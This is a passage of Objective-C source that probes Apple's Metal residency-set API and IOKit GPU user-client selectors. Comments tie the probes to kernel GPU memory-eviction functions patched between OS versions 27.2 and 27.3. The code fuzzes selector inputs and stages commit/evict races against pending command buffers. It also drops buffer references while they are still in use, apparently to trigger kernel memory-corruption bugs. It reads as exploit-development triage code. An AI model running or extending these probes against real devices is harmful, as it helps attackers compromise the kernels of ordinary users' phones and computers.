        if (mtlDev && resDescCls && [mtlDev respondsToSelector:newResSel]) {
            id rDesc = [[resDescCls alloc] init];
            SEL capSel = NSSelectorFromString(@"setInitialCapacity:");
            if ([rDesc respondsToSelector:capSel]) {
                ((void (*)(id, SEL, NSUInteger))[rDesc methodForSelector:capSel])(rDesc, capSel, 8);
            }
            NSError *rErr = nil;
            id rSet = ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDesc, &rErr);
            NSMutableArray<NSString *> *resMethods = [NSMutableArray array];
            if (rSet) {
                unsigned int rmCnt = 0;
                Method *rms = class_copyMethodList([rSet class], &rmCnt);
                if (rms) {
                    for (unsigned int ri = 0; ri < rmCnt && resMethods.count < 18; ri++) {
                        const char *sn = sel_getName(method_getName(rms[ri]));
                        if (sn) [resMethods addObject:[NSString stringWithUTF8String:sn]];
                    }
                    free(rms);
                }
                NSMutableArray<NSString *> *resIvars = [NSMutableArray array];
                Class walkCls = [rSet class];
                while (walkCls && walkCls != [NSObject class] && resIvars.count < 24) {
                    unsigned int ivCnt = 0;
                    Ivar *ivs = class_copyIvarList(walkCls, &ivCnt);
                    if (ivs) {
                        for (unsigned int ii = 0; ii < ivCnt && resIvars.count < 24; ii++) {
                            const char *ivn = ivar_getName(ivs[ii]);
                            const char *ivt = ivar_getTypeEncoding(ivs[ii]);
                            if (ivn) [resIvars addObject:[NSString stringWithFormat:@"%s(%s)", ivn, ivt ?: "?"]];
                        }
                        free(ivs);
                    }
                    walkCls = class_getSuperclass(walkCls);
                }
                SEL addAllocSel = NSSelectorFromString(@"addAllocation:");
                SEL rmAllocSel = NSSelectorFromString(@"removeAllocation:");
                SEL commitResSel = NSSelectorFromString(@"commit");
                SEL reqResSel = NSSelectorFromString(@"requestResidency");
                SEL endResSel = NSSelectorFromString(@"endResidency");
                SEL invResSel = NSSelectorFromString(@"invalidate");
                SEL allocSzSel = NSSelectorFromString(@"allocatedSize");
                id b2 = [mtlDev respondsToSelector:bufLenSel] ? ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 16384, 0) : nil;
                if ([rSet respondsToSelector:addAllocSel]) {
                    if (mtlBuf) ((void (*)(id, SEL, id))[rSet methodForSelector:addAllocSel])(rSet, addAllocSel, mtlBuf);
                    if (b2) ((void (*)(id, SEL, id))[rSet methodForSelector:addAllocSel])(rSet, addAllocSel, b2);
                }
                if ([rSet respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSet methodForSelector:commitResSel])(rSet, commitResSel);
                if ([rSet respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSet methodForSelector:reqResSel])(rSet, reqResSel);
                uint64_t rSz1 = [rSet respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSet methodForSelector:allocSzSel])(rSet, allocSzSel) : 0;
                uint64_t g28r[2] = {0}; uint32_t c28r = 2;
                kern_return_t k28r = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28r, &c28r, NULL, NULL);
                if (b2 && [rSet respondsToSelector:rmAllocSel]) ((void (*)(id, SEL, id))[rSet methodForSelector:rmAllocSel])(rSet, rmAllocSel, b2);
                if ([rSet respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSet methodForSelector:commitResSel])(rSet, commitResSel);
                uint64_t rSz2 = [rSet respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSet methodForSelector:allocSzSel])(rSet, allocSzSel) : 0;
                if ([rSet respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSet methodForSelector:endResSel])(rSet, endResSel);
                if ([rSet respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSet methodForSelector:invResSel])(rSet, invResSel);
                [report appendFormat:@"  MTLResidencySet(%@): err=%@ sz=(%llu->%llu) sel28=0x%x[0x%llx,0x%llx] ivars=[%@] methods=[%@]\n",
                 NSStringFromClass([rSet class]), rErr ? rErr.localizedDescription : @"none",
                 rSz1, rSz2, k28r, g28r[0], g28r[1], [resIvars componentsJoinedByString:@","], [resMethods componentsJoinedByString:@","]];

                // Partial-evict & collector-grace probe (27.2->27.3 IOGPUGroupMemory::evict / disable_partial_evict target)
                id rSet2 = ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDesc, &rErr);
                if (rSet2) {
                    SEL qAddResSel = NSSelectorFromString(@"addResidencySet:");
                    SEL qRemResSel = NSSelectorFromString(@"removeResidencySet:");
                    SEL qCmdBufSel = NSSelectorFromString(@"commandBuffer");
                    SEL cbCommitSel = NSSelectorFromString(@"commit");
                    SEL cbWaitSel = NSSelectorFromString(@"waitUntilCompleted");
                    BOOL qAttached = NO;
                    if (mtlQ && [mtlQ respondsToSelector:qAddResSel]) {
                        ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSet2);
                        qAttached = YES;
                    }
                    NSMutableArray *evBufs = [NSMutableArray arrayWithCapacity:32];
                    for (int bi = 0; bi < 32; bi++) {
                        id buf = [mtlDev respondsToSelector:bufLenSel] ?
                            ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 65536, 0) : nil;
                        if (buf) {
                            [evBufs addObject:buf];
                            if ([rSet2 respondsToSelector:addAllocSel]) {
                                ((void (*)(id, SEL, id))[rSet2 methodForSelector:addAllocSel])(rSet2, addAllocSel, buf);
                            }
                        }
                    }
                    if ([rSet2 respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSet2 methodForSelector:commitResSel])(rSet2, commitResSel);
                    if ([rSet2 respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSet2 methodForSelector:reqResSel])(rSet2, reqResSel);
                    if (mtlQ && [mtlQ respondsToSelector:qCmdBufSel]) {
                        id evCb = ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel);
                        if (evCb && [evCb respondsToSelector:cbCommitSel]) {
                            ((void (*)(id, SEL))[evCb methodForSelector:cbCommitSel])(evCb, cbCommitSel);
                            if ([evCb respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[evCb methodForSelector:cbWaitSel])(evCb, cbWaitSel);
                        }
                    }
                    uint64_t evSz1 = [rSet2 respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSet2 methodForSelector:allocSzSel])(rSet2, allocSzSel) : 0;
                    uint64_t g28e1[2] = {0}; uint32_t c28e1 = 2;
                    kern_return_t k28e1 = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28e1, &c28e1, NULL, NULL);
                    for (NSUInteger bi = 0; bi < evBufs.count / 2; bi++) {
                        if ([rSet2 respondsToSelector:rmAllocSel]) {
                            ((void (*)(id, SEL, id))[rSet2 methodForSelector:rmAllocSel])(rSet2, rmAllocSel, evBufs[bi]);
                        }
                    }
                    if ([rSet2 respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSet2 methodForSelector:commitResSel])(rSet2, commitResSel);
                    uint64_t evSz2 = [rSet2 respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSet2 methodForSelector:allocSzSel])(rSet2, allocSzSel) : 0;
                    // Drop half of the remaining references without removing from set first, then endResidency/invalidate
                    if (evBufs.count >= 24) {
                        [evBufs removeObjectsInRange:NSMakeRange(0, 16)];
                    }
                    uint64_t g28e2[2] = {0}; uint32_t c28e2 = 2;
                    kern_return_t k28e2 = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28e2, &c28e2, NULL, NULL);
                    NSMutableArray<NSString *> *resSelProbe = [NSMutableArray array];
                    const uint32_t rsels[] = { 29, 32, 33, 34, 41, 42 };
                    for (size_t rsi = 0; rsi < sizeof(rsels) / sizeof(rsels[0]); rsi++) {
                        uint64_t rIn[2] = { g28e1[0], g28e1[1] };
                        uint64_t rOut[2] = {0}; uint32_t rOc = 2;
                        kern_return_t rkr = io->callMethod(gpuConn, rsels[rsi], rIn, 2, NULL, 0, rOut, &rOc, NULL, NULL);
                        if (rkr != (kern_return_t)0xe00002c2 && rkr != (kern_return_t)0xe00002c7) {
                            [resSelProbe addObject:[NSString stringWithFormat:@"s%u=0x%x", rsels[rsi], rkr]];
                        }
                    }
                    // Probe sel=42 input shapes (0..4 scalars + 8..64B structs) & evictsImmediately descriptor lifecycle
                    for (uint32_t s42sc = 0; s42sc <= 4; s42sc++) {
                        if (s42sc == 2) continue;
                        uint64_t s42In[4] = { g28e1[1], g28e1[0], 1, 0 };
                        uint64_t s42Out[2] = {0}; uint32_t s42Oc = 2;
                        kern_return_t r42s = io->callMethod(gpuConn, 42, s42sc ? s42In : NULL, s42sc, NULL, 0, s42Out, &s42Oc, NULL, NULL);
                        if (r42s != (kern_return_t)0xe00002c2 && r42s != (kern_return_t)0xe00002c7) {
                            [resSelProbe addObject:[NSString stringWithFormat:@"s42(%usc)=0x%x", s42sc, r42s]];
                        }
                    }
                    const size_t s42StSzs[] = { 8, 16, 32, 64 };
                    for (size_t s42i = 0; s42i < sizeof(s42StSzs) / sizeof(s42StSzs[0]); s42i++) {
                        uint8_t s42St[64] = {0};
                        memcpy(s42St, &g28e1[1], sizeof(uint64_t));
                        uint8_t s42OutSt[64] = {0}; size_t s42OutSz = sizeof(s42OutSt);
                        kern_return_t r42st = io->callMethod(gpuConn, 42, NULL, 0, s42St, s42StSzs[s42i], NULL, NULL, s42OutSt, &s42OutSz);
                        if (r42st != (kern_return_t)0xe00002c2 && r42st != (kern_return_t)0xe00002c7) {
                            [resSelProbe addObject:[NSString stringWithFormat:@"s42(st%zu)=0x%x(o%zu)", s42StSzs[s42i], r42st, s42OutSz]];
                        }
                    }
                    if (qAttached && [mtlQ respondsToSelector:qRemResSel]) {
                        ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSet2);
                    }
                    if ([rSet2 respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSet2 methodForSelector:endResSel])(rSet2, endResSel);
                    if ([rSet2 respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSet2 methodForSelector:invResSel])(rSet2, invResSel);
                    [evBufs removeAllObjects];
                    // Active-command-buffer evictsImmediately check
                    [KPLog.shared append:@"[iokit.selectors] MTLResidencySet evictsImmediately start"];
                    int evImmOk = 0;
                    id rDescImm = [[resDescCls alloc] init];
                    SEL setEvImmSel = NSSelectorFromString(@"setEvictsImmediately:");
                    if (rDescImm && [rDescImm respondsToSelector:setEvImmSel]) {
                        ((void (*)(id, SEL, BOOL))[rDescImm methodForSelector:setEvImmSel])(rDescImm, setEvImmSel, YES);
                    }
                    if (rDescImm && [rDescImm respondsToSelector:capSel]) {
                        ((void (*)(id, SEL, NSUInteger))[rDescImm methodForSelector:capSel])(rDescImm, capSel, 16);
                    }
                    NSError *immErr = nil;
                    id rSetImm = rDescImm ? ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDescImm, &immErr) : nil;
                    if (rSetImm) {
                        id immBuf = [mtlDev respondsToSelector:bufLenSel] ?
                            ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 65536, 0) : nil;
                        if (immBuf && [rSetImm respondsToSelector:addAllocSel]) {
                            ((void (*)(id, SEL, id))[rSetImm methodForSelector:addAllocSel])(rSetImm, addAllocSel, immBuf);
                        }
                        if ([rSetImm respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:commitResSel])(rSetImm, commitResSel);
                        if ([rSetImm respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:reqResSel])(rSetImm, reqResSel);
                        if (mtlQ && [mtlQ respondsToSelector:qAddResSel] && [mtlQ respondsToSelector:qCmdBufSel]) {
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSetImm);
                            id immCb = ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel);
                            if (immCb && [immCb respondsToSelector:cbCommitSel]) {
                                ((void (*)(id, SEL))[immCb methodForSelector:cbCommitSel])(immCb, cbCommitSel);
                                SEL rmAllSel = NSSelectorFromString(@"removeAllAllocations");
                                if ([rSetImm respondsToSelector:rmAllSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:rmAllSel])(rSetImm, rmAllSel);
                                if ([rSetImm respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:commitResSel])(rSetImm, commitResSel);
                                if ([immCb respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[immCb methodForSelector:cbWaitSel])(immCb, cbWaitSel);
                                evImmOk = 1;
                            }
                            if ([mtlQ respondsToSelector:qRemResSel]) ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSetImm);
                        }
                        if ([rSetImm respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:endResSel])(rSetImm, endResSel);
                        if ([rSetImm respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSetImm methodForSelector:invResSel])(rSetImm, invResSel);
                    }
                    // Two-set shared allocation residency/evict interleaving (27.2->27.3 IOGPUGroupMemory::evict target)
                    NSString *twoSetInfo = @"skip";
                    id rSetA = ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDesc, &rErr);
                    id rSetB = ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDesc, &rErr);
                    if (rSetA && rSetB && mtlQ && [mtlQ respondsToSelector:qAddResSel]) {
                        NSMutableArray *sharedBufs = [NSMutableArray arrayWithCapacity:8];
                        for (int sbi = 0; sbi < 8; sbi++) {
                            id sb = [mtlDev respondsToSelector:bufLenSel] ?
                                ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 65536, 0) : nil;
                            if (sb) {
                                [sharedBufs addObject:sb];
                                if ([rSetA respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetA methodForSelector:addAllocSel])(rSetA, addAllocSel, sb);
                                if ([rSetB respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetB methodForSelector:addAllocSel])(rSetB, addAllocSel, sb);
                            }
                        }
                        if ([rSetA respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetA methodForSelector:commitResSel])(rSetA, commitResSel);
                        if ([rSetB respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetB methodForSelector:commitResSel])(rSetB, commitResSel);
                        if ([rSetA respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSetA methodForSelector:reqResSel])(rSetA, reqResSel);
                        if ([rSetB respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSetB methodForSelector:reqResSel])(rSetB, reqResSel);
                        ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSetA);
                        ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSetB);
                        id cb1 = [mtlQ respondsToSelector:qCmdBufSel] ? ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel) : nil;
                        if (cb1 && [cb1 respondsToSelector:cbCommitSel]) ((void (*)(id, SEL))[cb1 methodForSelector:cbCommitSel])(cb1, cbCommitSel);
                        uint64_t szA1 = [rSetA respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetA methodForSelector:allocSzSel])(rSetA, allocSzSel) : 0;
                        uint64_t szB1 = [rSetB respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetB methodForSelector:allocSzSel])(rSetB, allocSzSel) : 0;
                        for (id sb in sharedBufs) {
                            if ([rSetA respondsToSelector:rmAllocSel]) ((void (*)(id, SEL, id))[rSetA methodForSelector:rmAllocSel])(rSetA, rmAllocSel, sb);
                        }
                        if ([rSetA respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetA methodForSelector:commitResSel])(rSetA, commitResSel);
                        [sharedBufs removeAllObjects];
                        id cb2 = [mtlQ respondsToSelector:qCmdBufSel] ? ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel) : nil;
                        if (cb2 && [cb2 respondsToSelector:cbCommitSel]) {
                            ((void (*)(id, SEL))[cb2 methodForSelector:cbCommitSel])(cb2, cbCommitSel);
                            if ([cb2 respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[cb2 methodForSelector:cbWaitSel])(cb2, cbWaitSel);
                        }
                        if (cb1 && [cb1 respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[cb1 methodForSelector:cbWaitSel])(cb1, cbWaitSel);
                        uint64_t szA2 = [rSetA respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetA methodForSelector:allocSzSel])(rSetA, allocSzSel) : 0;
                        uint64_t szB2 = [rSetB respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetB methodForSelector:allocSzSel])(rSetB, allocSzSel) : 0;
                        if ([mtlQ respondsToSelector:qRemResSel]) {
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSetA);
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSetB);
                        }
                        if ([rSetA respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSetA methodForSelector:endResSel])(rSetA, endResSel);
                        if ([rSetB respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSetB methodForSelector:endResSel])(rSetB, endResSel);
                        if ([rSetA respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSetA methodForSelector:invResSel])(rSetA, invResSel);
                        if ([rSetB respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSetB methodForSelector:invResSel])(rSetB, invResSel);
                        twoSetInfo = [NSString stringWithFormat:@"A(%llu->%llu),B(%llu->%llu)", szA1, szA2, szB1, szB2];
                    }
                    // Concurrent residency-set commit/evict race against scheduled command buffer (27.2->27.3 freeToWireSysMemoryStrictLRU)
                    NSString *resRaceInfo = @"skip";
                    id rSetRace = rDescImm ? ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDescImm, &immErr) : nil;
                    if (rSetRace && mtlQ && [mtlQ respondsToSelector:qAddResSel] && [mtlQ respondsToSelector:qCmdBufSel]) {
                        NSMutableArray *rBufs = [NSMutableArray arrayWithCapacity:8];
                        for (int ri = 0; ri < 8; ri++) {
                            id rb = [mtlDev respondsToSelector:bufLenSel] ?
                                ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 262144, 0) : nil;
                            if (rb) [rBufs addObject:rb];
                        }
                        if (rBufs.count) {
                            for (id rb in rBufs) {
                                if ([rSetRace respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetRace methodForSelector:addAllocSel])(rSetRace, addAllocSel, rb);
                            }
                            if ([rSetRace respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetRace methodForSelector:commitResSel])(rSetRace, commitResSel);
                            if ([rSetRace respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSetRace methodForSelector:reqResSel])(rSetRace, reqResSel);
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSetRace);
                            dispatch_group_t rg = dispatch_group_create();
                            dispatch_queue_t rq = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                            __block uint64_t rPreSz = [rSetRace respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetRace methodForSelector:allocSzSel])(rSetRace, allocSzSel) : 0;
                            for (int round = 0; round < 6; round++) {
                                id rcb = ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel);
                                if (rcb && [rcb respondsToSelector:cbCommitSel]) ((void (*)(id, SEL))[rcb methodForSelector:cbCommitSel])(rcb, cbCommitSel);
                                dispatch_group_async(rg, rq, ^{
                                    for (NSUInteger bi = 0; bi < rBufs.count; bi++) {
                                        if ((bi & 1) == (NSUInteger)(round & 1)) {
                                            if ([rSetRace respondsToSelector:rmAllocSel]) ((void (*)(id, SEL, id))[rSetRace methodForSelector:rmAllocSel])(rSetRace, rmAllocSel, rBufs[bi]);
                                        } else {
                                            if ([rSetRace respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetRace methodForSelector:addAllocSel])(rSetRace, addAllocSel, rBufs[bi]);
                                        }
                                    }
                                    if ([rSetRace respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetRace methodForSelector:commitResSel])(rSetRace, commitResSel);
                                });
                                if (rcb && [rcb respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[rcb methodForSelector:cbWaitSel])(rcb, cbWaitSel);
                            }
                            dispatch_group_wait(rg, DISPATCH_TIME_FOREVER);
                            uint64_t rPostSz = [rSetRace respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetRace methodForSelector:allocSzSel])(rSetRace, allocSzSel) : 0;
                            if ([mtlQ respondsToSelector:qRemResSel]) ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSetRace);
                            resRaceInfo = [NSString stringWithFormat:@"%llu->%llu", rPreSz, rPostSz];
                        }
                        if ([rSetRace respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSetRace methodForSelector:endResSel])(rSetRace, endResSel);
                        if ([rSetRace respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSetRace methodForSelector:invResSel])(rSetRace, invResSel);
                    }
                    NSString *manyRaceInfo = @"skip";
                    id rSetMany = rDescImm ? ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDescImm, &immErr) : nil;
                    if (rSetMany && mtlQ && [mtlQ respondsToSelector:qAddResSel] && [mtlQ respondsToSelector:qCmdBufSel]) {
                        NSMutableArray *mBufs = [NSMutableArray arrayWithCapacity:256];
                        for (int mi = 0; mi < 256; mi++) {
                            id mb = [mtlDev respondsToSelector:bufLenSel] ?
                                ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 65536, 0) : nil;
                            if (mb) [mBufs addObject:mb];
                        }
                        if (mBufs.count) {
                            for (id mb in mBufs) {
                                if ([rSetMany respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetMany methodForSelector:addAllocSel])(rSetMany, addAllocSel, mb);
                            }
                            if ([rSetMany respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetMany methodForSelector:commitResSel])(rSetMany, commitResSel);
                            if ([rSetMany respondsToSelector:reqResSel]) ((void (*)(id, SEL))[rSetMany methodForSelector:reqResSel])(rSetMany, reqResSel);
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, rSetMany);
                            uint64_t mPreSz = [rSetMany respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetMany methodForSelector:allocSzSel])(rSetMany, allocSzSel) : 0;
                            dispatch_group_t mg = dispatch_group_create();
                            dispatch_queue_t mq = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                            for (int rnd = 0; rnd < 4; rnd++) {
                                id mcb = ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel);
                                if (mcb && [mcb respondsToSelector:cbCommitSel]) ((void (*)(id, SEL))[mcb methodForSelector:cbCommitSel])(mcb, cbCommitSel);
                                dispatch_group_async(mg, mq, ^{
                                    for (NSUInteger bi = 0; bi < mBufs.count; bi++) {
                                        if ((bi & 1) == (NSUInteger)(rnd & 1)) {
                                            if ([rSetMany respondsToSelector:rmAllocSel]) ((void (*)(id, SEL, id))[rSetMany methodForSelector:rmAllocSel])(rSetMany, rmAllocSel, mBufs[bi]);
                                        } else {
                                            if ([rSetMany respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[rSetMany methodForSelector:addAllocSel])(rSetMany, addAllocSel, mBufs[bi]);
                                        }
                                    }
                                    if ([rSetMany respondsToSelector:commitResSel]) ((void (*)(id, SEL))[rSetMany methodForSelector:commitResSel])(rSetMany, commitResSel);
                                });
                                if (mcb && [mcb respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[mcb methodForSelector:cbWaitSel])(mcb, cbWaitSel);
                            }
                            dispatch_group_wait(mg, DISPATCH_TIME_FOREVER);
                            uint64_t mPostSz = [rSetMany respondsToSelector:allocSzSel] ? ((uint64_t (*)(id, SEL))[rSetMany methodForSelector:allocSzSel])(rSetMany, allocSzSel) : 0;
                            if ([mtlQ respondsToSelector:qRemResSel]) ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, rSetMany);
                            manyRaceInfo = [NSString stringWithFormat:@"%lu:%llu->%llu", (unsigned long)mBufs.count, mPreSz, mPostSz];
                        }
                        if ([rSetMany respondsToSelector:endResSel]) ((void (*)(id, SEL))[rSetMany methodForSelector:endResSel])(rSetMany, endResSel);
                        if ([rSetMany respondsToSelector:invResSel]) ((void (*)(id, SEL))[rSetMany methodForSelector:invResSel])(rSetMany, invResSel);
                    }
                    [report appendFormat:@"  MTLResidencySet evict: q=%d imm=%d sz=(%llu->%llu) k28=(0x%x:0x%llx,0x%x:0x%llx) twoSet=[%@] race=[%@] many=[%@] rsels=[%@]\n",
                     (int)qAttached, evImmOk, evSz1, evSz2, k28e1, g28e1[1], k28e2, g28e2[1],
                     twoSetInfo, resRaceInfo, manyRaceInfo, resSelProbe.count ? [resSelProbe componentsJoinedByString:@","] : @"none"];

                    // Multi-set wired pressure + partial evict / member removal while GPU work is pending (27.3b1 IOGPUGroupMemory::evict)
                    NSString *resPressInfo = @"skip";
                    if (mtlQ && [mtlQ respondsToSelector:qAddResSel] && [mtlQ respondsToSelector:qCmdBufSel]) {
                        NSMutableArray *pSets = [NSMutableArray arrayWithCapacity:4];
                        NSMutableArray *pBufs = [NSMutableArray arrayWithCapacity:256];
                        int pOk = 0;
                        for (int si = 0; si < 4; si++) {
                            id ps = rDescImm ? ((id (*)(id, SEL, id, NSError **))[mtlDev methodForSelector:newResSel])(mtlDev, newResSel, rDescImm, &immErr) : nil;
                            if (!ps) continue;
                            for (int bi = 0; bi < 64; bi++) {
                                id pb = [mtlDev respondsToSelector:bufLenSel] ?
                                    ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 1048576, 0) : nil;
                                if (pb) {
                                    [pBufs addObject:pb];
                                    if ([ps respondsToSelector:addAllocSel]) ((void (*)(id, SEL, id))[ps methodForSelector:addAllocSel])(ps, addAllocSel, pb);
                                }
                            }
                            if ([ps respondsToSelector:commitResSel]) ((void (*)(id, SEL))[ps methodForSelector:commitResSel])(ps, commitResSel);
                            if ([ps respondsToSelector:reqResSel]) ((void (*)(id, SEL))[ps methodForSelector:reqResSel])(ps, reqResSel);
                            ((void (*)(id, SEL, id))[mtlQ methodForSelector:qAddResSel])(mtlQ, qAddResSel, ps);
                            [pSets addObject:ps];
                        }
                        id pcb = ((id (*)(id, SEL))[mtlQ methodForSelector:qCmdBufSel])(mtlQ, qCmdBufSel);
                        if (pcb && [pcb respondsToSelector:cbCommitSel]) ((void (*)(id, SEL))[pcb methodForSelector:cbCommitSel])(pcb, cbCommitSel);
                        for (NSUInteger si = 0; si < pSets.count; si += 2) {
                            id ps = pSets[si];
                            SEL rmAllSel2 = NSSelectorFromString(@"removeAllAllocations");
                            if ([ps respondsToSelector:rmAllSel2]) ((void (*)(id, SEL))[ps methodForSelector:rmAllSel2])(ps, rmAllSel2);
                            if ([ps respondsToSelector:commitResSel]) ((void (*)(id, SEL))[ps methodForSelector:commitResSel])(ps, commitResSel);
                            if ([mtlQ respondsToSelector:qRemResSel]) ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, ps);
                            if ([ps respondsToSelector:endResSel]) ((void (*)(id, SEL))[ps methodForSelector:endResSel])(ps, endResSel);
                            if ([ps respondsToSelector:invResSel]) ((void (*)(id, SEL))[ps methodForSelector:invResSel])(ps, invResSel);
                            pOk++;
                        }
                        if (pcb && [pcb respondsToSelector:cbWaitSel]) ((void (*)(id, SEL))[pcb methodForSelector:cbWaitSel])(pcb, cbWaitSel);
                        for (NSUInteger si = 1; si < pSets.count; si += 2) {
                            id ps = pSets[si];
                            if ([mtlQ respondsToSelector:qRemResSel]) ((void (*)(id, SEL, id))[mtlQ methodForSelector:qRemResSel])(mtlQ, qRemResSel, ps);
                            if ([ps respondsToSelector:endResSel]) ((void (*)(id, SEL))[ps methodForSelector:endResSel])(ps, endResSel);
                            if ([ps respondsToSelector:invResSel]) ((void (*)(id, SEL))[ps methodForSelector:invResSel])(ps, invResSel);
                            pOk++;
                        }
                        resPressInfo = [NSString stringWithFormat:@"sets=%lu,bufs=%lu,done=%d",
                                        (unsigned long)pSets.count, (unsigned long)pBufs.count, pOk];
                        [pBufs removeAllObjects];
                        [pSets removeAllObjects];
                    }
                    [report appendFormat:@"  MTLResidencySet pressure(27.3b1): %@\n", resPressInfo];
                }
            } else {
                [report appendFormat:@"  MTLResidencySet: nil err=%@\n", rErr ? rErr.localizedDescription : @"none"];
            }
        }
        mtlBuf = nil;
        mtlTex = nil;
        mtlEv = nil;
        mtlQ = nil;
